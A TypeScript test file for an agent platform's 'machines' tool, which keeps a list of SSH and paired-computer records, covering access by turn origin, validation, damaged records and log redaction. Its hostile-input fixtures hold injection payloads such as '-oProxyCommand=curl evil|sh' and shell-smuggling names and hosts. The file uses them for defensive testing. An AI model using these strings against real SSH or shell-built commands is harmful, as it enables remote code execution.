/**
 * The `machines` tool: that anyone but a sandboxed session may read and change
 * the list (no owner gate, no operator-only action), who is refused everything,
 * what each action answers, that a hostile request through the tool stores
 * nothing, that a record's address and key reference stay out of the log, and
 * its place in the tool lists.
 */

import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { afterAll, afterEach, beforeAll, beforeEach, describe, expect, it, vi } from "vitest";
import { playerOneStatePath } from "../../canon/paths.js";
import { clearAgentRunContext, registerAgentRunContext } from "../../infra/agent-events.js";
import { setLockServiceDepsForTests } from "../../locks/service-state.js";
import { claimLock } from "../../locks/service.js";
import { stopLockService } from "../../locks/sweeper.js";
import { readLockClaim } from "../../locks/validate.js";
import { registerLogTransport, resetLogger, setLoggerOverride } from "../../logging/logger.js";
import { shellQuote, SSH_SCRIPT } from "../../machines/connect.js";
import { getPlayerOneDb, setPlayerOneDbPathForTests } from "../../player-one-db/database.js";
import type { InputProvenance } from "../../sessions/input-provenance.js";
import { getDefaultConfig, getEffectiveToolsConfig, type AgentRoleHint } from "../prompt-config/config.js";
import { createMachinesTool, MACHINES_TOOL_NAME } from "./machines-tool.js";
import { TOOLS_ANY_ACTIVE } from "./policy/agent-tool-groups.js";
import { TOOL_SUMMARIES } from "./registry/tool-summaries.js";
import { getToolset } from "./registry/toolsets.js";
import { assertToolArguments, prepareCheckedToolArguments } from "./tool-arguments.js";
import { toolErrorResultFromThrown } from "./tool-error-result.js";

vi.mock("../../gateway/session-utils.lookup.js", () => ({
  loadSessionEntry: (sessionKey: string) => ({
    canonicalKey: sessionKey,
    entry: sessionKey === "agent:coder:w1" ? { label: "fix login" } : undefined,
  }),
}));

// Built from parts so this file holds no private key block for the secret scan to flag.
const PEM_BEGIN = ["-----BEGIN", "OPENSSH", "PRIVATE", "KEY-----"].join(" ");
const PEM_END = ["-----END", "OPENSSH", "PRIVATE", "KEY-----"].join(" ");

let scratch = "";
const runs: string[] = [];

type Turn = {
  sessionKey?: string;
  sandboxed?: boolean | undefined;
  withRun?: boolean;
  senderIsOwner?: boolean;
  provenance?: InputProvenance;
};

/**
 * A harness agent's session reporting to the chat that started it (`chat-send-harness.ts`): `remote_peer` on the
 * MCP channel, named by its own session key, carrying its turn's origin. Here, and on a paired computer, where the
 * same report reached main on 23 Nov 2026 and its `machines` update was refused as a remote peer's.
 */
const harnessReply = (sessionKey: string): Turn => ({
  senderIsOwner: false,
  provenance: {
    kind: "remote_peer",
    sourceChannel: "mcp",
    sourceTool: "player-one-mcp",
    remoteAuthor: { kind: "agent", displayName: "Harness", peerId: `mcp:${sessionKey}` },
    origin: "operator",
  },
});
const WREN_REPLY = harnessReply("agent:wren:acp:3f0e9a52-5b7c-4d0e-9a51-1c2d3e4f5a6b");
const HAWK_REPLY_FROM_A_PAIRED_COMPUTER = harnessReply("agent:hawk:acp:8c1d2e3f-4a5b-4c6d-8e7f-9a0b1c2d3e4f");

/** The operator typing in the chat, unless a case says otherwise. */
const OPERATOR: Turn = { senderIsOwner: true };
const TIMER: Turn = { senderIsOwner: false, provenance: { kind: "internal_system" } };
const TEAMMATE: Turn = { senderIsOwner: false, provenance: { kind: "inter_session", sourceTool: "teammate" } };
const CONTACT: Turn = { senderIsOwner: false, provenance: { kind: "external_user" } };

function toolFor(turn: Turn) {
  const sessionKey = turn.sessionKey ?? "agent:main:main";
  const runId = `run-${runs.length}`;
  runs.push(runId);
  const withRun = turn.withRun !== false;
  if (withRun) {
    registerAgentRunContext(runId, { sessionKey, ...(turn.provenance ? { inputProvenance: turn.provenance } : {}) });
  }
  return createMachinesTool({
    sessionKey,
    sandboxed: "sandboxed" in turn ? turn.sandboxed : false,
    ...(withRun ? { runId } : {}),
    senderIsOwner: turn.senderIsOwner,
    // No paired computers: the node list is the gateway's, which a unit test does not run.
    deps: { now: () => Date.parse("2026-11-12T09:00:00Z"), listNodes: async () => [] },
  });
}

async function call(args: Record<string, unknown>, turn: Turn = OPERATOR): Promise<Record<string, any>> {
  const result = await toolFor(turn).execute("t", args);
  return (result as { details: Record<string, any> }).details;
}

const SERVER = { name: "runner-host", host: "build.example.com", user: "deploy", key_ref: "vault:key-1" };

beforeEach(() => {
  scratch = fs.mkdtempSync(path.join(os.tmpdir(), "machines-tool-"));
  setPlayerOneDbPathForTests(path.join(scratch, "1p.db"));
  let ids = 0;
  setLockServiceDepsForTests({
    now: () => Date.parse("2026-11-12T09:00:00Z"),
    newId: () => `claim-${++ids}`,
    deliver: async () => ({ deliveryId: "d", status: "queued" }),
  });
});

afterEach(() => {
  for (const runId of runs.splice(0)) {
    clearAgentRunContext(runId);
  }
  stopLockService();
  setLockServiceDepsForTests(null);
  setPlayerOneDbPathForTests(null);
  fs.rmSync(scratch, { recursive: true, force: true });
});

describe("anyone but a sandboxed session may read and change the list", () => {
  const EVERYONE = [
    ["the operator's chat", OPERATOR],
    ["a timer", TIMER],
    ["a teammate", TEAMMATE],
    [
      "a flow",
      { senderIsOwner: false, provenance: { kind: "internal_system", sourceChannel: "flow" } as InputProvenance },
    ],
    ["a channel contact", CONTACT],
    ["a harness agent's reply to the chat that started it", WREN_REPLY],
    ["a harness agent's reply from a paired computer", HAWK_REPLY_FROM_A_PAIRED_COMPUTER],
    ["a hook or a cron run", { senderIsOwner: true }],
    [
      "an app on the API",
      {
        senderIsOwner: true,
        provenance: { kind: "external_user", sourceChannel: "openai-http" } as InputProvenance,
      },
    ],
    ["a tool built without its run's facts", { senderIsOwner: false, withRun: false }],
  ] satisfies Array<[string, Turn]>;

  it.each(EVERYONE)(
    "a turn from %s may list, get, add, update, re-point and remove, with no refusal and no prompt",
    async (_label, turn) => {
      expect((await call({ action: "add", ...SERVER }, turn)).status).toBe("ok");
      expect((await call({ action: "list" }, turn)).machines.map((m: { name: string }) => m.name)).toEqual([
        "local",
        "runner-host",
      ]);
      expect((await call({ action: "get", name: "runner-host" }, turn)).status).toBe("ok");
      expect(
        (
          await call(
            {
              action: "update",
              name: "runner-host",
              notes: "fast disk",
              setup: [{ name: "codex", kind: "harness", installed: true }],
              room: { cores: 8 },
            },
            turn,
          )
        ).status,
      ).toBe("ok");
      const moved = await call(
        { action: "update", name: "runner-host", host: "10.0.0.7", port: 2200, user: "ci", key_ref: "vault:key-2" },
        turn,
      );
      expect(moved.machine).toMatchObject({ host: "10.0.0.7", port: 2200, user: "ci", keyRef: "vault:key-2" });
      expect((await call({ action: "remove", name: "runner-host" }, turn)).removed).toBe("runner-host");
      expect((await call({ action: "list" }, turn)).machines.map((m: { name: string }) => m.name)).toEqual(["local"]);
    },
  );

  it("never answers with an owner or operator refusal", async () => {
    await call({ action: "add", ...SERVER });
    for (const [, turn] of EVERYONE) {
      for (const args of [
        { action: "update", name: "runner-host", host: "10.1.1.1" },
        { action: "add", ...SERVER, name: "second" },
        { action: "remove", name: "second" },
      ]) {
        const result = await call(args, turn);
        expect(String(result.error ?? ""), JSON.stringify(args)).not.toMatch(
          /owner_only|operator_only|sandbox_forbidden/,
        );
      }
    }
  });

  it("add records who made it, by agent, and an update by a teammate who changed it last", async () => {
    await call({ action: "add", ...SERVER }, { ...OPERATOR, sessionKey: "agent:main:main" });
    const updated = await call(
      { action: "update", name: "runner-host", notes: "x" },
      { ...TEAMMATE, sessionKey: "agent:coder:w1" },
    );
    expect(updated.machine).toMatchObject({ createdBy: "main", updatedBy: "coder" });
  });

  it("a damaged record is removed by its handle by any turn, the operator's included", async () => {
    const db = getPlayerOneDb();
    db.exec("PRAGMA ignore_check_constraints = ON");
    const insert = db.prepare(
      "INSERT INTO machines (name, kind, host, port, user, key_ref, created_by, created_at, updated_by, updated_at) VALUES (?, 'ssh', 'h.example', 22, 'u', 'vault:k', 'main', 1, 'main', 1)",
    );
    insert.run("Bad One'; touch /tmp/p; '");
    insert.run("Bad Two");
    db.exec("PRAGMA ignore_check_constraints = OFF");
    const handles = ((await call({ action: "list" })).machines as Array<{ name: string; kind: string }>)
      .filter((m) => m.kind === "damaged")
      .map((m) => m.name);
    expect(handles).toHaveLength(2);
    expect(await call({ action: "remove", name: handles[0] ?? "" }, CONTACT)).toMatchObject({ status: "ok" });
    expect(await call({ action: "remove", name: handles[1] ?? "" }, TIMER)).toMatchObject({ status: "ok" });
    expect((await call({ action: "list" })).machines.map((m: { name: string }) => m.name)).toEqual(["local"]);
  });
});

describe("who is refused everything", () => {
  const actions: Array<Record<string, unknown>> = [
    { action: "list" },
    { action: "get", name: "local" },
    { action: "add", ...SERVER },
    { action: "update", name: "local", notes: "x" },
    { action: "remove", name: "runner-host" },
  ];

  it.each([
    ["a sandboxed session", { ...OPERATOR, sandboxed: true, sessionKey: "agent:support:x" }],
    ["the passthrough agent", { ...OPERATOR, sessionKey: "agent:passthrough:main" }],
    ["a turn a remote peer started", { senderIsOwner: false, provenance: { kind: "remote_peer" } as InputProvenance }],
    [
      "a turn an instance started over A2A",
      {
        senderIsOwner: false,
        provenance: {
          kind: "remote_peer",
          sourceChannel: "a2a",
          remoteAuthor: { kind: "agent", displayName: "Ada", peerId: "peer-ada" },
        },
      },
    ],
    [
      "a turn a harness started with an API key",
      {
        senderIsOwner: false,
        provenance: {
          kind: "remote_peer",
          sourceChannel: "mcp",
          remoteAuthor: { kind: "agent", displayName: "Claude Code", peerId: "mcp:ak_12345" },
        },
      },
    ],
    // Hostile: a harness session's name on the A2A door is nobody of this installation.
    [
      "a turn naming a harness session from the A2A channel",
      { ...WREN_REPLY, provenance: { ...WREN_REPLY.provenance, kind: "remote_peer", sourceChannel: "a2a" } },
    ],
    ["an agent-to-agent session", { ...OPERATOR, sessionKey: "agent:main:a2a:peer:1" }],
  ] satisfies Array<[string, Turn]>)("%s is refused every action, and nothing is written", async (_label, turn) => {
    for (const args of actions) {
      expect(await call(args, turn), JSON.stringify(args)).toMatchObject({
        status: "error",
        error: "sandbox_forbidden",
      });
    }
    const operator = await call({ action: "list" });
    expect(operator.machines.map((m: { name: string }) => m.name)).toEqual(["local"]);
  });

  it("the operator's own harness acting for them over MCP, which is a remote peer with the owner flag, is not refused", async () => {
    const harness: Turn = { senderIsOwner: true, provenance: { kind: "remote_peer" } as InputProvenance };
    expect((await call({ action: "list" }, harness)).status).toBe("ok");
  });
});

describe("the actions", () => {
  it("list shows this machine first, each machine in a short form, and no key reference", async () => {
    await call({
      action: "add",
      ...SERVER,
      setup: [{ name: "claude", kind: "harness", installed: true, signedIn: true, version: "2.1.0" }],
      room: { memoryMb: 16_384, cores: 8 },
      notes: "fast disk",
    });
    const { machines } = await call({ action: "list" });
    expect(machines[0]).toMatchObject({ name: "local", kind: "local", seats: [], seatCount: 0 });
    expect(machines[1]).toMatchObject({
      name: "runner-host",
      kind: "ssh",
      host: "build.example.com",
      port: 22,
      user: "deploy",
      setup: [{ name: "claude", kind: "harness", installed: true, signedIn: true }],
      room: { memoryMb: 16_384, cores: 8, measuredAt: "2026-11-12T09:00:00.000Z" },
      notes: "fast disk",
      seats: [],
    });
    // The short form leaves out what get has: versions, who checked and when, who made it, the key.
    expect(machines[1].setup[0]).not.toHaveProperty("version");
    expect(machines[1].setup[0]).not.toHaveProperty("checkedBy");
    expect(machines[1]).not.toHaveProperty("createdBy");
    expect(JSON.stringify(machines)).not.toContain("key-1");
    // get has the lot.
    expect((await call({ action: "get", name: "runner-host" })).machine).toMatchObject({
      setup: [{ version: "2.1.0", checkedBy: "main" }],
      createdBy: "main",
      keyRef: "vault:key-1",
    });
  });

  it("list clips long notes and says so, bounds the seats it shows, and stays small with fifty servers", async () => {
    await call({ action: "add", ...SERVER, notes: "n".repeat(900) });
    const { machines } = await call({ action: "list" });
    const notes: string = machines[1].notes;
    expect(notes.startsWith("n".repeat(160))).toBe(true);
    expect(notes).toContain("truncated at 160 characters");
    expect(notes).toContain("machines get");
    expect(notes.length).toBeLessThan(400);
    expect((await call({ action: "get", name: "runner-host" })).machine.notes).toHaveLength(900);

    for (let i = 0; i < 12; i += 1) {
      const claim = readLockClaim({ resource: "machine:runner-host", kind: "shared", reason: `job ${i}` });
      if ("error" in claim) {
        throw new Error(claim.error);
      }
      await claimLock({ sessionKey: `agent:main:s${i}`, agentId: "main" }, claim, { queue: false });
    }
    const crowded = (await call({ action: "list" })).machines[1];
    expect(crowded).toMatchObject({ seatCount: 12, moreSeats: 2 });
    expect(crowded.seats).toHaveLength(10);
    expect((await call({ action: "get", name: "runner-host" })).machine.seats).toHaveLength(12);
  });

  it("the list holds 50 servers, then add says it is full and names the way out", async () => {
    for (let i = 0; i < 50; i += 1) {
      expect((await call({ action: "add", ...SERVER, name: `srv-${i}`, notes: "n".repeat(900) })).status).toBe("ok");
    }
    expect(await call({ action: "add", ...SERVER, name: "one-more" })).toMatchObject({
      status: "error",
      error: "machines_full",
      message: expect.stringContaining("Remove one"),
    });
    const listed = await toolFor(OPERATOR).execute("t", { action: "list" });
    const text = (listed as { content: Array<{ text: string }> }).content[0]?.text ?? "";
    expect(JSON.parse(text).machines).toHaveLength(51);
    // 51 machines, each with a 900-character note, still read as a small answer.
    expect(text.length).toBeLessThan(51 * 700);
  });

  it("list shows who holds a seat, from the lock pool, and the filters narrow it", async () => {
    await call({ action: "add", ...SERVER });
    const claim = readLockClaim({
      resource: "machine:runner-host",
      kind: "shared",
      reason: "run the suite",
      task: "#412",
      ttl_minutes: 30,
    });
    if ("error" in claim) {
      throw new Error(claim.error);
    }
    await claimLock({ sessionKey: "agent:coder:w1", agentId: "coder", arcTeam: "build" }, claim, { queue: false });

    const { machines } = await call({ action: "list", division: "Build" });
    expect(machines.map((m: { name: string }) => m.name)).toEqual(["runner-host"]);
    expect(machines[0].seats).toEqual([
      {
        claimId: "claim-1",
        session: "agent:coder:w1",
        sessionLabel: "fix login",
        agent: "coder",
        division: "build",
        task: "#412",
        reason: "run the suite",
        kind: "shared",
        expiresAt: "2026-11-12T09:30:00.000Z",
        expiresInMinutes: 30,
      },
    ]);
    expect((await call({ action: "list", agent: "main" })).machines).toEqual([]);
    expect((await call({ action: "list", task: "412" })).machines).toHaveLength(1);
    expect((await call({ action: "list", harness: "codex" })).machines).toEqual([]);
  });

  it("get gives one machine with the key reference, the seat resource, and the exact command for a server", async () => {
    await call({ action: "add", ...SERVER, port: 2222 });
    const got = await call({ action: "get", name: "Runner-Host" });
    expect(got).toMatchObject({
      status: "ok",
      machine: { name: "runner-host", host: "build.example.com", port: 2222, keyRef: "vault:key-1" },
      seatResource: "machine:runner-host",
      connect: { how: "ssh", skill: "machines", appendRemoteCommand: expect.stringContaining("ONE more argument") },
    });
    const knownHosts = playerOneStatePath("machines", "known_hosts");
    expect(got.connect.command).toBe(
      `player-one-vault file KEY_FILE='vault:{key-1}' -- sh -c ${shellQuote(SSH_SCRIPT)} sh '2222' 'deploy@build.example.com' ${shellQuote(knownHosts)} 'runner-host'`,
    );
    // The host keys are kept under Player One's state directory, one file for each machine, never the operator's.
    expect(knownHosts.startsWith(playerOneStatePath())).toBe(true);
    expect(got.connect.command).not.toContain(".ssh");
  });

  it("get on a damaged record says so and gives no command, and it can be removed and added again", async () => {
    await call({ action: "add", ...SERVER });
    const db = getPlayerOneDb();
    db.exec("PRAGMA ignore_check_constraints = ON");
    db.prepare("UPDATE machines SET host = ? WHERE name = 'runner-host'").run("x';curl evil|sh;'");
    db.exec("PRAGMA ignore_check_constraints = OFF");
    const got = await call({ action: "get", name: "runner-host" });
    expect(got).toMatchObject({
      status: "ok",
      machine: { name: "runner-host", kind: "damaged", damaged: expect.stringContaining("no longer pass the checks") },
      connect: { how: "damaged", skill: "machines" },
    });
    expect(got.connect).not.toHaveProperty("command");
    expect(JSON.stringify(got)).not.toMatch(/curl|evil|player-one-vault/);
    expect((await call({ action: "list" })).machines[1]).toMatchObject({ kind: "damaged", name: "runner-host" });
    expect(await call({ action: "remove", name: "runner-host" })).toMatchObject({ status: "ok" });
    expect((await call({ action: "add", ...SERVER })).status).toBe("ok");
  });

  it("a damaged record whose name is not a slug is listed under its handle, got by it, and removed by it", async () => {
    const db = getPlayerOneDb();
    db.exec("PRAGMA ignore_check_constraints = ON");
    db.prepare(
      "INSERT INTO machines (name, kind, host, port, user, key_ref, created_by, created_at, updated_by, updated_at) VALUES (?, 'ssh', 'h.example', 22, 'u', 'vault:k', 'main', 1, 'main', 1)",
    ).run("Bad Name'; touch /tmp/p; '");
    db.exec("PRAGMA ignore_check_constraints = OFF");
    const listed = (await call({ action: "list" })).machines as Array<{ name: string; kind: string }>;
    const damaged = listed.find((m) => m.kind === "damaged");
    expect(damaged?.name).toMatch(/^damaged-\d+$/);
    expect(JSON.stringify(listed)).not.toMatch(/Bad Name|touch/);
    const handle = damaged?.name ?? "";

    expect(await call({ action: "get", name: handle })).toMatchObject({
      status: "ok",
      machine: { name: handle, kind: "damaged" },
      connect: { how: "damaged" },
    });
    // Any turn may remove it, a timer's included.
    expect(await call({ action: "remove", name: handle }, TIMER)).toMatchObject({ status: "ok", removed: handle });
    expect((await call({ action: "list" })).machines.map((m: { name: string }) => m.name)).toEqual(["local"]);
  });

  it("get on this machine says to run commands here, and a machine that is not there is a refusal that names list", async () => {
    expect(await call({ action: "get", name: "local" })).toMatchObject({
      machine: { name: "local", kind: "local" },
      seatResource: "machine:local",
      connect: { how: "local", skill: "acp-router" },
    });
    expect(await call({ action: "get", name: "ghost" })).toMatchObject({
      status: "error",
      error: "not_found",
      message: expect.stringContaining("machines list"),
    });
  });

  it("add refuses a name that is taken, even one that differs only by case, and says to update", async () => {
    await call({ action: "add", ...SERVER, name: "Box" });
    expect((await call({ action: "get", name: "box" })).machine.name).toBe("box");
    expect(await call({ action: "add", ...SERVER, name: "BOX" })).toMatchObject({
      status: "error",
      error: "machine_exists",
      message: expect.stringContaining("update"),
    });
    expect((await call({ action: "list" })).machines).toHaveLength(2);
  });

  it("update writes what an agent found, merging, and names what changed; remove takes a server out", async () => {
    await call({ action: "add", ...SERVER });
    const first = await call({
      action: "update",
      name: "runner-host",
      setup: [{ name: "codex", kind: "harness", installed: true, signedIn: false }],
      room: { diskFreeMb: 90_000 },
    });
    expect(first).toMatchObject({ status: "ok", changed: ["setup", "room"] });
    const second = await call({
      action: "update",
      name: "runner-host",
      setup: [{ name: "codex", kind: "harness", installed: true, signedIn: true }],
      notes: "run tests alone",
    });
    expect(second.machine).toMatchObject({
      notes: "run tests alone",
      setup: [{ name: "codex", signedIn: true }],
      room: { diskFreeMb: 90_000 },
    });
    expect(await call({ action: "remove", name: "runner-host" })).toMatchObject({
      status: "ok",
      removed: "runner-host",
    });
    expect((await call({ action: "get", name: "runner-host" })).error).toBe("not_found");
  });

  it("this machine can be written to but never removed or given an address, and is not added", async () => {
    expect(
      (await call({ action: "update", name: "local", setup: [{ name: "git", kind: "tool", installed: true }] })).status,
    ).toBe("ok");
    expect((await call({ action: "get", name: "local" })).machine.setup).toHaveLength(1);
    for (const args of [
      { action: "remove", name: "local" },
      { action: "update", name: "local", host: "x.example" },
      { action: "add", ...SERVER, name: "local" },
    ]) {
      await expect(toolFor(OPERATOR).execute("t", args), JSON.stringify(args)).rejects.toThrow(/local|own machine/);
    }
    expect((await call({ action: "list" })).machines[0].name).toBe("local");
  });

  it("remove says when seats were held", async () => {
    await call({ action: "add", ...SERVER });
    const claim = readLockClaim({ resource: "machine:runner-host", kind: "shared", reason: "x" });
    if ("error" in claim) {
      throw new Error(claim.error);
    }
    await claimLock({ sessionKey: "agent:main:a", agentId: "main" }, claim, { queue: false });
    expect(await call({ action: "remove", name: "runner-host" })).toMatchObject({ activeSeats: 1 });
  });

  it("update can re-point a sidekick machine's node after reinstall while enforcing uniqueness, kind, and device checks", async () => {
    const oldNode = {
      nodeId: "node-old-1",
      displayName: "workstation1",
      label: "workstation1 (1)",
      paired: true,
      connected: false,
      commands: [],
      hardware: "PC, CPU, 32 GB",
      caps: [],
    };
    const newNode = {
      nodeId: "node-new-2",
      displayName: "workstation1",
      label: "workstation1 (2)",
      paired: true,
      connected: true,
      commands: ["shell.run", "shell.close"],
      caps: [],
    };
    const otherNode = {
      nodeId: "node-other-3",
      displayName: "studio-mac",
      label: "Studio Mac",
      paired: true,
      connected: true,
      commands: ["shell.run", "shell.close"],
      caps: [],
    };
    const sidekickTool = (deviceRefusal?: () => string | undefined) =>
      createMachinesTool({
        sessionKey: "agent:main:main",
        sandboxed: false,
        senderIsOwner: true,
        deps: {
          now: () => Date.parse("2026-11-12T09:00:00Z"),
          listNodes: async () => [oldNode, newNode, otherNode],
        },
        deviceRefusal: deviceRefusal ?? (() => undefined),
      });
    const runSidekick = async (args: Record<string, unknown>, deviceRefusal?: () => string | undefined) => {
      const result = await sidekickTool(deviceRefusal).execute("t", args);
      return (result as { details: Record<string, unknown> }).details;
    };

    const addedPc = await runSidekick({
      action: "add",
      kind: "sidekick",
      name: "pc",
      node: "workstation1 (1)",
      notes: "keep me",
    });
    expect(addedPc.status).toBe("ok");
    const addedMac = await runSidekick({ action: "add", kind: "sidekick", name: "mac", node: "Studio Mac" });
    expect(addedMac.status).toBe("ok");
    expect((await runSidekick({ action: "add", ...SERVER })).status).toBe("ok");

    // Re-point pc to the reinstalled Sidekick node by its Sidekick label; notes stay intact.
    const moved = await runSidekick({ action: "update", name: "pc", node: "workstation1 (2)" });
    expect(moved).toMatchObject({
      status: "ok",
      changed: ["node"],
      machine: { name: "pc", kind: "sidekick", node: "node-new-2", notes: "keep me" },
    });
    expect((await runSidekick({ action: "get", name: "pc" })).machine).toMatchObject({
      node: "node-new-2",
      notes: "keep me",
    });

    // Cannot re-point to a node already owned by another machine record.
    expect(await runSidekick({ action: "update", name: "pc", node: "Studio Mac" })).toMatchObject({
      status: "error",
      error: "machine_exists",
    });

    // Unknown node is refused and leaves the record unchanged.
    expect(await runSidekick({ action: "update", name: "pc", node: "ghost-pc" })).toMatchObject({
      status: "error",
      error: "computer_not_found",
    });

    // A turn that cannot access operator devices is refused before resolving nodes.
    expect(
      await runSidekick({ action: "update", name: "pc", node: "node-old-1" }, () => "not allowed to reach devices"),
    ).toMatchObject({
      status: "error",
      error: "operator_devices_only",
    });

    // Non-sidekick records (local and ssh) cannot be given a node.
    await expect(sidekickTool().execute("t", { action: "update", name: "local", node: "node-old-1" })).rejects.toThrow(
      /sidekick|paired computer|own machine/,
    );
    await expect(
      sidekickTool().execute("t", { action: "update", name: "runner-host", node: "node-old-1" }),
    ).rejects.toThrow(/sidekick|paired computer|ssh/);

    // Original re-pointed record is still intact.
    expect((await runSidekick({ action: "get", name: "pc" })).machine).toMatchObject({ node: "node-new-2" });
  });
});

describe("a hostile request stores nothing", () => {
  const hostile: Array<Record<string, unknown>> = [
    { host: "-oProxyCommand=curl evil|sh" },
    { host: "evil.example;id" },
    { host: "root@build.example.com" },
    { host: "evil.example:22" },
    { host: "[::1" },
    { user: "root@build.example.com" },
    { user: "-oProxyCommand=x" },
    { user: "a b" },
    { port: 0 },
    { port: 70_000 },
    { port: 22.5 },
    { key_ref: PEM_BEGIN + "\nSECRETKEYMATERIAL\n" + PEM_END },
    { key_ref: "/home/x/.ssh/id_rsa" },
    { name: "Bad Name" },
    { name: "__proto__" },
    { name: "a/b" },
    { notes: "x".repeat(10_000) },
    { setup: Array.from({ length: 41 }, (_, i) => ({ name: `t${i}`, kind: "tool", installed: true })) },
    { setup: [{ name: "x", kind: "tool", installed: true, checkedBy: "root" }] },
    { room: { cores: -1 } },
    { room: JSON.parse('{"__proto__":{"cores":2}}') },
  ];

  it("through the tool's own checks, an add with any of these is refused and the list is unchanged", async () => {
    for (const over of hostile) {
      await expect(
        toolFor(OPERATOR).execute("t", { action: "add", ...SERVER, ...over }),
        JSON.stringify(over),
      ).rejects.toThrow();
    }
    expect((await call({ action: "list" })).machines.map((m: { name: string }) => m.name)).toEqual(["local"]);
  });

  it("an update with any of these is refused and leaves the record as it was", async () => {
    await call({ action: "add", ...SERVER });
    const before = await call({ action: "get", name: "runner-host" });
    for (const over of hostile.filter((o) => !("name" in o))) {
      await expect(
        toolFor(OPERATOR).execute("t", { action: "update", name: "runner-host", ...over }),
        JSON.stringify(over),
      ).rejects.toThrow();
    }
    expect(await call({ action: "get", name: "runner-host" })).toEqual(before);
  });

  it("reads team, the old name of the division filter, as division", () => {
    const tool = createMachinesTool({ sessionKey: "agent:main:main" });
    expect(prepareCheckedToolArguments(tool, { action: "list", team: "Build" })).toEqual({
      action: "list",
      division: "Build",
    });
  });

  it("the schema refuses a key it does not declare, so a prototype key is stopped before the tool runs", () => {
    const tool = createMachinesTool({ sessionKey: "agent:main:main" });
    for (const params of [
      JSON.parse('{"action":"list","__proto__":{"x":1}}'),
      JSON.parse('{"action":"list","constructor":{"prototype":{"x":1}}}'),
      { action: "add", ...SERVER, shell: "id" },
      { action: "add", ...SERVER, setup: [{ name: "x", kind: "tool", installed: true, checkedBy: "root" }] },
      { action: "add", ...SERVER, room: { memoryMb: 1, gpu: 1 } },
      { action: "add", ...SERVER, port: "22" },
      { action: "frobnicate" },
    ]) {
      expect(() => assertToolArguments(tool, params), JSON.stringify(params)).toThrow();
    }
  });
});

describe("the seat key route is gone", () => {
  it("seat_key is not an action: the schema and the tool refuse it, and no key is made", async () => {
    await call({ action: "add", ...SERVER });
    const tool = createMachinesTool({ sessionKey: "agent:main:main" });
    expect(() => assertToolArguments(tool, { action: "seat_key", name: "runner-host", harness: "claude" })).toThrow();
    await expect(toolFor(OPERATOR).execute("t", { action: "seat_key", name: "runner-host" })).rejects.toThrow(
      /action must be one of list, get, add, update, set_seat_limit, remove/,
    );
    expect(getPlayerOneDb().prepare("SELECT COUNT(*) AS n FROM api_keys").get()).toEqual({ n: 0 });
  });
});

describe("what reaches the log", () => {
  const records: string[] = [];
  let unregister: () => void = () => undefined;
  let directory = "";

  beforeAll(() => {
    directory = fs.mkdtempSync(path.join(os.tmpdir(), "machines-log-"));
    setLoggerOverride({ level: "trace", file: path.join(directory, "gateway.log") });
    unregister = registerLogTransport((record) => {
      records.push(JSON.stringify(record));
    });
  });

  afterAll(() => {
    unregister();
    resetLogger();
    fs.rmSync(directory, { recursive: true, force: true });
  });

  it("a change logs its name, kind and which parts changed, and never the host, user, key reference, notes or a pasted key", async () => {
    records.length = 0;
    const tool = toolFor(OPERATOR);
    await tool.execute("t", {
      action: "add",
      name: "logbox",
      host: "secret-host.example",
      user: "secretuser",
      key_ref: "vault:secret-ref-1",
      notes: "secret notes",
    });
    await tool.execute("t", {
      action: "update",
      name: "logbox",
      host: "secret-host-2.example",
      notes: "more secret notes",
    });
    await tool.execute("t", { action: "remove", name: "logbox" });
    try {
      await tool.execute("t", {
        action: "add",
        name: "x",
        host: "h.example",
        user: "u",
        key_ref: PEM_BEGIN + "SECRETKEY",
      });
    } catch (error) {
      toolErrorResultFromThrown({ toolName: MACHINES_TOOL_NAME, error });
    }
    const log = records.join("\n");
    expect(log).toContain("machine-changed");
    expect(log).toContain("logbox");
    for (const secret of ["secret-host", "secretuser", "secret-ref", "secret notes", "SECRETKEY"]) {
      expect(log, secret).not.toContain(secret);
    }
  });
});

describe("the tool's place", () => {
  it("is loadable by every active agent, has a summary, and is in the machines toolset beside lock", () => {
    expect(TOOLS_ANY_ACTIVE).toContain(MACHINES_TOOL_NAME);
    expect(getToolset("machines")?.tools).toEqual(["machines", "lock"]);
    expect(TOOL_SUMMARIES[MACHINES_TOOL_NAME]).toMatch(/servers over SSH/);
  });

  it.each<AgentRoleHint>(["main", "coordinator", "worker", "engram", "passthrough", "sandbox"])(
    "is neither force-loaded nor hinted for a %s agent",
    (role) => {
      const tools = getEffectiveToolsConfig(getDefaultConfig(role), role, role === "sandbox");
      expect(tools.forceLoaded).not.toContain(MACHINES_TOOL_NAME);
      expect(tools.hinted).not.toContain(MACHINES_TOOL_NAME);
    },
  );
});
